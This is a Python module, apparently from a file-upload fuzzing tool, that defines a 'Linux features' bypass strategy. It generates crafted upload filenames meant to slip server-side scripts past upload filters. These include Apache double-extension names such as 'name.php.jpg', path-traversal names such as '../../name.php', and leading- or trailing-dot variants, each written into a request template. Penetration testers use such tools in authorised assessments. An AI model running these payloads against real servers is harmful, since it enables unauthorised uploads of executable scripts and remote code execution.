# -*- coding: utf-8 -*-
"""Linux 特性绕过策略"""

from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts
from ..utils.constants import BACKEND_LANGUAGES


class LinuxFeaturesStrategy(FuzzStrategy):
    name = "linux_features"
    description = "Linux/Unix filesystem bypass techniques"
    category = "linux_features"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            apache_patterns = [
                '{}.{}.jpg'.format(base_name, ext),
                '{}.{}.png'.format(base_name, ext),
                '{}.{}.gif'.format(base_name, ext),
                '{}.jpg.{}'.format(base_name, ext),
            ]

            for pattern in apache_patterns:
                yield self._replace_filename(template, filename_match, pattern)

            traversal_patterns = [
                '../{}.{}'.format(base_name, ext),
                '../../{}.{}'.format(base_name, ext),
                '../../../{}.{}'.format(base_name, ext),
                '..../{}.{}'.format(base_name, ext),
                '..\\{}.{}'.format(base_name, ext),
            ]

            for pattern in traversal_patterns:
                yield self._replace_filename(template, filename_match, pattern)

            yield self._replace_filename(template, filename_match,
                                        '.{}.{}'.format(base_name, ext))

            yield self._replace_filename(template, filename_match,
                                        '{}.{}.'.format(base_name, ext))
